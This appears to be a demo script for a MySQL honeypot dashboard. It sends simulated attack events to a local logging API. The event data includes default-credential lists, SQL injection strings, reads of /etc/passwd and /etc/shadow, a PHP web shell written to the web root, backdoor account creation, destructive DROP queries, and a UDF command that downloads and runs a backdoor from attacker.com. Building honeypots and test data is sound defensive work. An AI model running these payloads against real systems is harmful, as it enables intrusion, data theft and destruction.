#!/usr/bin/env python3
"""
MySQL Honeypot Attack Demo
==========================
Demonstrates MySQL brute force and SQL injection attacks.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 3306

# Common MySQL credentials
MYSQL_CREDENTIALS = [
    ("root", ""),
    ("root", "root"),
    ("root", "mysql"),
    ("root", "password"),
    ("root", "123456"),
    ("root", "admin"),
    ("root", "toor"),
    ("mysql", "mysql"),
    ("admin", "admin"),
    ("admin", "password"),
    ("test", "test"),
    ("user", "user"),
    ("guest", "guest"),
    ("debian-sys-maint", ""),
    ("mariadb.sys", ""),
    ("phpmyadmin", ""),
]

# SQL injection payloads
SQL_INJECTIONS = [
    # Authentication bypass
    "' OR '1'='1",
    "' OR '1'='1' --",
    "admin'--",
    "' UNION SELECT 1,username,password FROM users--",
    "1' AND 1=1--",
    
    # Information gathering
    "SELECT @@version",
    "SELECT user()",
    "SELECT database()",
    "SHOW DATABASES",
    "SHOW TABLES",
    "SELECT * FROM information_schema.tables",
    "SELECT * FROM mysql.user",
    
    # File operations
    "SELECT LOAD_FILE('/etc/passwd')",
    "SELECT LOAD_FILE('/etc/shadow')",
    "SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'",
    "SELECT * INTO OUTFILE '/tmp/data.csv'",
    
    # Privilege escalation
    "GRANT ALL PRIVILEGES ON *.* TO 'hacker'@'%' IDENTIFIED BY 'hacked'",
    "CREATE USER 'backdoor'@'%' IDENTIFIED BY 'secret123'",
    
    # Destructive queries
    "DROP TABLE users; --",
    "DROP DATABASE production; --",
    "TRUNCATE TABLE customers;",
    "DELETE FROM logs WHERE 1=1;",
    "UPDATE users SET password='hacked' WHERE 1=1;",
]

# UDF (User Defined Function) exploits
UDF_EXPLOITS = [
    "CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
    "SELECT sys_exec('id')",
    "SELECT sys_exec('wget http://attacker.com/backdoor -O /tmp/bd && chmod +x /tmp/bd && /tmp/bd')",
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "103.152.118.{}",
    "198.51.100.{}",
    "91.240.118.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def log_attack(port: int, source_ip: str, attack_type: str,
                     credentials: tuple = None, command: str = None, payload: str = None):
    """Log attack to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "mysql",
    }
    if credentials:
        data["credentials"] = {"username": credentials[0], "password": credentials[1]}
    if command:
        data["command"] = command
    if payload:
        data["payload"] = payload

    async with httpx.AsyncClient(timeout=5.0) as client:
        response = await client.post(f"{API_URL}/api/attacks/log", json=data)
        return response.status_code == 201


async def demo_mysql_brute_force(port: int, count: int = 12):
    """Demonstrate MySQL credential brute force."""
    print(f"\n🗄️  MySQL Brute Force Demo (Port {port})")
    print("=" * 50)
    print("Simulating credential stuffing against MySQL...\n")
    
    for i in range(count):
        creds = random.choice(MYSQL_CREDENTIALS)
        source_ip = random_ip()
        
        success = await log_attack(port, source_ip, "brute_force", credentials=creds)
        status = "✓" if success else "✗"
        pwd_display = creds[1] if creds[1] else "(empty)"
        print(f"  {status} [{i+1:2d}/{count}] {source_ip:18s} → {creds[0]}:{pwd_display}")
        await asyncio.sleep(random.uniform(0.2, 0.5))
    
    print(f"\n✅ Sent {count} brute force attempts")


async def demo_sql_injection(port: int):
    """Demonstrate SQL injection attacks."""
    print(f"\n💉 SQL Injection Demo (Port {port})")
    print("=" * 50)
    print("Simulating various SQL injection techniques...\n")
    
    # Categorize injections
    categories = [
        ("Authentication Bypass", SQL_INJECTIONS[0:5]),
        ("Information Gathering", SQL_INJECTIONS[5:12]),
        ("File Operations", SQL_INJECTIONS[12:16]),
        ("Destructive Queries", SQL_INJECTIONS[20:25]),
    ]
    
    for category, queries in categories:
        print(f"\n  📌 {category}:")
        source_ip = random_ip()
        
        for query in queries[:3]:  # Show 3 from each category
            await log_attack(port, source_ip, "sql_injection", command=query)
            print(f"     → {query[:50]}{'...' if len(query) > 50 else ''}")
            await asyncio.sleep(0.2)
    
    print(f"\n✅ Demonstrated multiple SQL injection categories")


async def demo_data_exfiltration(port: int):
    """Demonstrate data exfiltration attempt."""
    print(f"\n📤 Data Exfiltration Demo (Port {port})")
    print("=" * 50)
    print("Simulating attacker extracting sensitive data...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Successful login
    await log_attack(port, source_ip, "authentication_success", credentials=("root", "root"))
    print("  1️⃣  Logged in as root")
    await asyncio.sleep(0.3)
    
    # Enumeration
    enum_queries = [
        "SHOW DATABASES",
        "USE customers",
        "SHOW TABLES",
        "DESCRIBE users",
        "SELECT COUNT(*) FROM users",
    ]
    
    print("  2️⃣  Enumerating database...")
    for query in enum_queries:
        await log_attack(port, source_ip, "command_execution", command=query)
        print(f"      → {query}")
        await asyncio.sleep(0.2)
    
    # Data extraction
    print("  3️⃣  Extracting sensitive data...")
    exfil_queries = [
        "SELECT * FROM users",
        "SELECT username, password, email FROM users",
        "SELECT * FROM credit_cards",
        "SELECT * FROM orders WHERE total > 1000",
    ]
    
    for query in exfil_queries:
        await log_attack(port, source_ip, "data_exfiltration", command=query)
        print(f"      → {query}")
        await asyncio.sleep(0.2)
    
    # Export data
    print("  4️⃣  Exporting to file...")
    export_query = "SELECT * FROM users INTO OUTFILE '/tmp/stolen_data.csv'"
    await log_attack(port, source_ip, "data_exfiltration", command=export_query)
    print(f"      → {export_query}")
    
    print(f"\n✅ Simulated complete data exfiltration attack")


async def demo_udf_exploit(port: int):
    """Demonstrate UDF privilege escalation."""
    print(f"\n🔓 UDF Privilege Escalation Demo (Port {port})")
    print("=" * 50)
    print("Simulating User Defined Function exploit for RCE...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Login
    await log_attack(port, source_ip, "authentication_success", credentials=("root", ""))
    print("  1️⃣  Logged in with empty password")
    await asyncio.sleep(0.3)
    
    # Check privileges
    await log_attack(port, source_ip, "command_execution", command="SELECT @@secure_file_priv")
    print("  2️⃣  Checking file privileges...")
    await asyncio.sleep(0.2)
    
    # UDF exploit chain
    print("  3️⃣  Deploying UDF exploit...")
    for cmd in UDF_EXPLOITS:
        await log_attack(port, source_ip, "exploit", command=cmd)
        print(f"      → {cmd[:50]}{'...' if len(cmd) > 50 else ''}")
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Simulated UDF-based remote code execution")


async def main():
    parser = argparse.ArgumentParser(description="MySQL Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="MySQL honeypot port")
    parser.add_argument("--demo", choices=["brute", "sqli", "exfil", "udf", "all"],
                        default="all", help="Demo type to run")
    parser.add_argument("--count", type=int, default=12, help="Number of brute force attempts")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("       MySQL HONEYPOT ATTACK DEMONSTRATION")
    print("=" * 60)
    print(f"Target Port: {args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["brute", "all"]:
        await demo_mysql_brute_force(args.port, args.count)

    if args.demo in ["sqli", "all"]:
        await demo_sql_injection(args.port)

    if args.demo in ["exfil", "all"]:
        await demo_data_exfiltration(args.port)

    if args.demo in ["udf", "all"]:
        await demo_udf_exploit(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
